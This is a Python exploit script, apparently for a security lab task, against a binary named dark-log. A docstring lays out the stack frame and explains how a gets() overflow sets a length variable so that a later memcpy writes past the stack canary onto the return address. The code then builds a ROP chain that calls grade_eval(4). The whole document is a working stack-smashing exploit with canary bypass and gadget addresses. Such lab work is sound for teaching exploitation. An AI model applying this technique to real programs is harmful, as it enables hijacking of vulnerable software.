#!/usr/bin/env python3
"""Task 4: build the payload that bypasses the stack canary of attack/dark-log.

The canary
----------
`dark-log` is compiled with `-fstack-protector`; `input()` has the frame

    rbp-0x120 : f.expression[128]   <- gets() buffer
    rbp-0x0a0 : f.logMsg[128]
    rbp-0x020 : int f.len           <- set to 0 before gets(), but overflowable
    rbp-0x018 : char f.pad[8]
    rbp-0x008 : stack canary        <- compared with fs:0x28 on return
    rbp+0x000 : saved %rbp
    rbp+0x008 : return address

Writing with `gets` all the way to the return address would necessarily
overwrite the canary, and `__stack_chk_fail` would kill the process.  But the
canary is checked only *after* the function's own copy:

    gets(f.expression);
    memcpy(f.logMsg + f.len, f.expression, 128);   /* compiled inline */

and `f.len` is a local variable that our overflow can modify.  The generated
code computes the destination as

    rax = f.len;                  (0x401719, %rbp-0x20, attacker-controlled)
    rdx = rbp - 0x120;
    rdx += 0x80;                  -> rbp - 0xa0  (= f.logMsg)
    rax += rdx;                   -> f.logMsg + f.len

Choosing **f.len = 0xa0** makes the destination equal to `rbp`, so the 128
bytes we wrote into `expression` are copied on top of the saved %rbp and the
return address -- *above* the canary, which stays untouched and still
validates.

Input layout (0x104 bytes total):
    0x000..0x007  "AAAAAAAA"      becomes the new %rbp
    0x008..0x00f  0x4018a3        return address -> pop rdi ; ret
    0x010..0x017  4               value popped into %rdi
    0x018..0x01f  0x4018a4        ret (alignment gadget)
    0x020..0x027  0x401677        grade_eval
    0x028..0x02f  0               grade_eval's return address
    0x030..0x07f  "E" padding     rest of the 128-byte block copied to rbp
    0x080..0x0ff  "D" padding     stays inside logMsg, unused
    0x100..0x103  0xa0            f.len (the key: dst = rbp)

The overflow stops at rbp-0x1c (+ the terminating NUL), 0x14 bytes below the
canary, so the canary is never written.  After the inline memcpy, the canary
comparison succeeds, then `leave ; ret` runs the ROP chain.

(`0x4018a3` is `pop rdi ; ret` decoded from the middle of `41 5f c3` in
`__libc_csu_init`; `0x4018a4` is the plain `ret` used to restore the ABI stack
alignment -- %rsp % 16 == 8 -- before entering `grade_eval`, so glibc's
`printf` does not fault on an unaligned SSE access.)
"""
import struct
import sys

p64 = lambda x: struct.pack("<Q", x)
p32 = lambda x: struct.pack("<I", x)

POP_RDI = 0x4018A3             # pop rdi ; ret
RET = 0x4018A4                 # ret (stack alignment)
GRADE_EVAL = 0x401677          # void grade_eval(int grade)

block = p64(0x4141414141414141)  #  0..7   new %rbp
block += p64(POP_RDI)            #  8..15  return address -> gadget
block += p64(4)                  # 16..23  %rdi = 4
block += p64(RET)                # 24..31  alignment gadget
block += p64(GRADE_EVAL)         # 32..39  grade_eval(4)
block += p64(0)                  # 40..47  its return address
block = block.ljust(128, b"E")   # the 128 bytes memcpy() copies to rbp

payload = block                  # 0x00..0x7f  copied to rbp
payload += b"D" * 128            # 0x80..0xff  stays in logMsg, unused
payload += p32(0xA0)             # 0x100..0x103 f.len = 0xa0 -> dst = rbp

assert len(payload) == 0x104
sys.stdout.buffer.write(payload)
